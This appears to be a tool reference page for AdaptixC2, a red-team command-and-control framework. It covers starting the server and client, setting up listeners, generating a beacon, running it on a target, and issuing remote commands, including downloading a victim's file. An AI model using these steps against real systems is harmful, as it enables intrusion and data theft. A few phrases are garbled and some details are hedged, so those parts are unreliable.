# Introduction

+ AdaptixC2 is a modern, extensible C2 framework with a Go-based server and a rich graphical client.
+ Designed for authorized red team operations: extensible listeners, diverse agent types, and beaconing flexibility.
+ Ships with adaptixserver (the C2 core) and adaptixclient (the operator GUI) as separate tools.
+ Features multi-protocol listeners (TCP, HTTP/HTTPS with custom profiles), file management, and shellcode loaders.

# Commands

1. **Start the Adaptix server on the C2 host:**
```bash
$ ./adaptixserver -p 443 -C 8000
```
+ First run prompts or reads profile config for the graphical/API password; keep it safe.

2. **Connect the operator client GUI to the server:**
```bash
$ ./adaptixclient
```
+ Enter the server address, TLS port for operator graph (cert from server's own CA).

3. **Create a listener through the client GUI:**
+ Listeners panel > "+": choose Listener TCP or HTTP/S, set the port and click "Save Listener".

4. **Generate a beacon payload:**
+ Payload panel: pick the profile (shellcode/exe/technique), listener, target OS/arch, click "Generate" and download the blob.

5. **Drop the payload on the target and verify the callback shows in Agents panel:**
```bash
$ .\beacon.exe
```
+ The agent appears with its host info; right-click for File Explorer, Terminal, and more.

6. **Interact with the agent from the GUI terminal or command panel:**
```bash
$ shell whoami
$ download C:\Users\victim\file.txt
```

## Options

+ `-p` sets the agent/listener port for agent traffic (443 is common for HTTPS blending).
+ `-C` sets the console/REST API port for adaptixclient to talk to the server.
+ Listener types (per profile): `beacon_http`, `beacon_tcp`, `beacon_smb`, all with custom profiles.
+ Agent options: kill date, working hours, sleep/jitter, verbose shellcode loader options.

## Notes

+ Authorization: use AdaptixC2 only against systems you own or have explicit authorization to test.
+ Kali install: `apt install adaptixc2` (may live in kali-rolling or be built from the GitHub releases).
+ Arch: `yay -S adaptixc2` from the AUR, or `go build` the server and client per the wiki.
+ The client and server use mTLS certs automatically generated on first server start.
+ Agent types today: Windows beacon EXE/shellcode; plan relay/LDAPS for Linux targets.
+ Check the server log (`Server > Server Logs` in the client) for troubleshooting callbacks.
